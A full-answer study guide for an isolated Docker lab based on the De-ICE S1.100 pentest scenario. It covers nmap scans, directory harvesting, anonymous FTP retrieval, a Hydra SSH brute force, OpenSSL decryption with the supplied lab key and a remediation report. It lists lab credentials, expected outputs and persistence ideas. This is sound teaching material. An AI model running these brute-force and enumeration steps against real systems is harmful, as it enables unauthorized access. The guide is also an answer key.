# Week 8 Study Guide — De-ICE S1.100 (full answers)

## 1. What this lab is

You are hired to pentest De-ICE Corporation's public web server. The CEO
believes regular Nessus scans make the system secure; your job is to show why
automated scanning alone is not enough. The lab reproduces the De-ICE S1.100
scenario in an isolated Docker bridge (`172.20.0.0/24`) with six containers:

| Host / service | IP | Ports | Notes |
|---|---|---|---|
| `smtp` (MailHog) | `172.20.0.2` | 1025 SMTP, 8025 web UI | catch-all mail; host UI `http://localhost:8025` |
| `ssh-target` | `172.20.0.3` | 22 SSH | host port `localhost:2222` maps to 22 |
| `ftp` | `172.20.0.4` | 21 FTP | anonymous read-only; host internal only |
| `web` | `172.20.0.5` | 80 HTTP | Apache, employee directory; internal only |
| `mail` (Dovecot) | `172.20.0.6` | 110 POP3, 143 IMAP | `aadams:smadaa`; internal only |
| `attacker` | `172.20.0.7` | — | Kali shell; tools in `/home/hacker/tools`, workspace `/home/hacker/lab` |

**Launch:** from repo root `./start.sh` (choose 8), `LAB_WEEK=8 ./start.sh`, or
`make run-week8`. Enter the attacker via `connect` in the launcher or
`docker exec -it week8-attacker bash`. Only one lab runs at a time.

## 2. Phase 1 — Reconnaissance (answers)

### 2.1 Network discovery
```bash
nmap -sn 172.20.0.0/24
```
**Hosts discovered:** `.1` gateway, `.2` smtp, `.3` ssh-target, `.4` ftp, `.5`
web, `.6` mail, `.7` attacker (your box). Use service names (`web`,
`ssh-target`, `ftp`, `smtp`, `mail`) or the fixed IPs above.

### 2.2 Port scan and service/version detection
```bash
nmap -sC -sV web ssh-target ftp smtp mail
```
(or `nmap -sC -sV 172.20.0.2-6`). **Expected open ports:**

| Host | Port | Service | Version / banner |
|---|---|---|---|
| `smtp` | 1025 | SMTP | MailHog SMTP |
| `smtp` | 8025 | HTTP | MailHog web UI |
| `ssh-target` | 22 | SSH | OpenSSH (Ubuntu) |
| `ftp` | 21 | FTP | pyftpdlib anonymous FTP |
| `web` | 80 | HTTP | Apache httpd 2.4 |
| `mail` | 110 | POP3 | Dovecot ready |
| `mail` | 143 | IMAP | Dovecot ready |

MailHog/Web/FTP are only reachable inside `lab_network` (except SSH 2222 and
MailHog UI/SMTP host mappings); this prevents collisions with local services.

## 3. Phase 2 — Web enumeration (answers)

```bash
curl -s http://web
curl -s http://web | grep -E '(Name|Email)'
```
**Employee directory discovered (all 5 rows):**

| Full name | Department | Email | Username | Extension |
|---|---|---|---|---|
| Alice Adams | Human Resources | `aadams@de-ice.net` | `aadams` | x1001 |
| Bob Banter | Information Technology | `bbanter@de-ice.net` | `bbanter` | x1002 |
| Carol Coffee | Finance Department | `ccoffee@de-ice.net` | `ccoffee` | x1003 |
| Dave Deeds | Marketing | `ddeeds@de-ice.net` | `ddeeds` | x1004 |
| Eve Eikman | Legal Affairs | `eeikman@de-ice.net` | `eeikman` | x1005 |

**Naming convention:** first initial + surname (`aadams`, `bbanter`, …).
The page also leaks software versions in the footer (old server details) — a
classic information-disclosure finding. `recon.sh` writes usernames to
`/home/hacker/lab/users.txt` and a weak password list (common passwords +
reversed usernames) to `/home/hacker/lab/passwords.txt`.

## 4. Phase 3 — FTP enumeration (answers)

Anonymous FTP is enabled, read-only, rooted at `/var/ftp` (mounted from
`ftp-data`). No FTP client is required (curl speaks FTP):
```bash
curl -s ftp://anonymous:anonymous@ftp/
curl -s ftp://anonymous:anonymous@ftp/incoming/
curl -s ftp://anonymous:anonymous@ftp/incoming/salary_dec2003.csv.enc \
     -o /home/hacker/lab/salary_dec2003.csv.enc
```
**Directories found:** `/incoming`. **File discovered:**
`salary_dec2003.csv.enc` (288 bytes, OpenSSL salted ciphertext).
**Authentication:** anonymous (username `anonymous`, password any/`anonymous`),
no write permissions. This is a finding: sensitive payroll ciphertext is
world-readable via anonymous FTP.

## 5. Phase 4 — SSH brute force (answers)

**Wordlist creation:** `recon.sh` creates `users.txt` (5 employees + root/admin)
and `passwords.txt` (common passwords + reversed usernames such as `smadaa` for
`aadams`, `retnabtb` for `bbanter`, `eeffocc`, `sdeedd`, `namkie`).

```bash
hydra -L /home/hacker/lab/users.txt -P /home/hacker/lab/passwords.txt \
      ssh://ssh-target -t 4 -f
```
**Successful credentials found:**

| Account | Password | Why weak |
|---|---|---|
| `aadams` | `smadaa` | `aadams` reversed (also `bbanter:password` exists) |

Hydra output line: `[22][ssh] host: ... login: aadams password: smadaa`.
Log in:
```bash
sshpass -p smadaa ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null aadams@ssh-target
whoami     # aadams
id         # uid=1000(aadams) gid=1000(aadams) groups=1000(aadams)
hostname   # target-ssh
```
**Privileges:** regular unprivileged user (`aadams`); no root shell is granted
by the lab. The lesson is weak password policy + predictable password pattern
(username reversed), not full root escalation.

## 6. Phase 5 — File analysis and decryption (answers)

The encrypted file's password **`HeadOfSecurity`** is the supplied weak
decryption key for this exercise (documented in the lab briefing/credentials
list; it is also a finding that a guessable/context-based passphrase protects
sensitive payroll data). Decrypt with OpenSSL:
```bash
openssl enc -aes-256-cbc -d -salt \
  -in /home/hacker/lab/salary_dec2003.csv.enc \
  -out /home/hacker/lab/salary_dec2003.csv \
  -k "HeadOfSecurity"
cat /home/hacker/lab/salary_dec2003.csv
```
**Decrypted content (exact expected rows):**
```csv
Employee Name,Department,Annual Salary,Start Date
Alice Adams,Human Resources,55000,2001-03-15
Bob Banter,Information Technology,65000,2000-08-22
Carol Coffee,Finance,58000,2002-01-10
Dave Deeds,Marketing,52000,2003-05-18
Eve Eikman,Legal Affairs,72000,1999-11-30
```
The warning `deprecated key derivation used` is harmless (OpenSSL 3 notes the
legacy salted KDF); decryption succeeds.

## 7. Mail services (answers)
```bash
# From attacker, check POP3/IMAP banners:
timeout 4 bash -c 'exec 3<>/dev/tcp/mail/110; head -1 <&3'
# +OK Dovecot (Ubuntu) ready.
timeout 4 bash -c 'exec 3<>/dev/tcp/mail/143; head -1 <&3'
# * OK [CAPABILITY IMAP4rev1 SASL-IR LOGIN-REFERRALS ID ENABLE IDLE LITERAL+ AUTH=PLAIN AUTH=LOGIN] Dovecot (Ubuntu) ready.
```
MailHog accepts SMTP on `smtp:1025` / host `localhost:1025`; Dovecot provides
POP3/IMAP on `mail:110`/`mail:143` (user `aadams` / `smadaa`).

## 8. Phase 6 — Analysis and reporting (model answers)

**Vulnerabilities discovered:**
1. **Information disclosure** — employee directory (names, emails, extensions,
   password naming pattern) and old software/banner details exposed on public
   Apache page.
2. **Weak authentication** — SSH account `aadams` uses reversed username
   `smadaa`; `bbanter` uses `password`; no MFA/lockout observed for lab.
3. **File security / weak cryptography** — payroll file encrypted with a
   guessable/context password (`HeadOfSecurity`), world-readable via anonymous FTP.
4. **Service configuration** — anonymous FTP allows read access; unnecessary POP3/
   IMAP/Telnet-like services exposed; old server info in footer.

**Risk assessment (example):**
| Vulnerability | Risk | Impact |
|---|---|---|
| Information disclosure | Low/Medium | enables targeted credential attacks |
| Weak SSH password | High | unauthorized SSH access to `aadams` |
| Anonymous FTP access to payroll | High/Critical | confidentiality breach, PII/salary + bank data |
| Weak file encryption | High | offline decryption of sensitive payroll file |

**Top three recommendations:**
1. Remove employee details/password hints from public pages; disable directory
   listing and version banners.
2. Enforce strong unique passwords/passphrases (no reversed usernames), MFA,
   SSH key-only auth, and login rate limiting/lockout; remove `bbanter:password`.
3. Disable anonymous FTP or restrict it to a separate non-sensitive share;
   remove sensitive files from FTP; use strong encryption/key management and
   audit access to payroll data.

**Bonus answers:**
- **Pattern:** SSH password `smadaa` = `aadams` reversed; weak passwords can be
  generated from context.
- **Other attack vectors:** web app input validation (XSS/SQLi), mail account
  `aadams:smadaa`, SMTP spoofing, old service versions.
- **Persistence:** stealing SSH keys/creating accounts/cron backdoors (in a real
  authorized test only demonstrate minimally and document; the lab doesn't ask
  you to actually persist).

## 9. Scripts and automated solver
Inside the attacker:
```bash
bash /home/hacker/tools/recon.sh     # discovery, scan, web harvest, wordlists
bash /home/hacker/tools/exploit.sh   # FTP download, Hydra, decrypt
```
From the host:
```bash
./scripts/solve-labs 8
```
The solver waits for services, harvests the directory/usernames, downloads
`salary_dec2003.csv.enc` via FTP, brute-forces `ssh-target`, verifies SSH as
`aadams`, decrypts with `HeadOfSecurity`, checks POP3/IMAP banners, and writes
`answers/week8.json`.
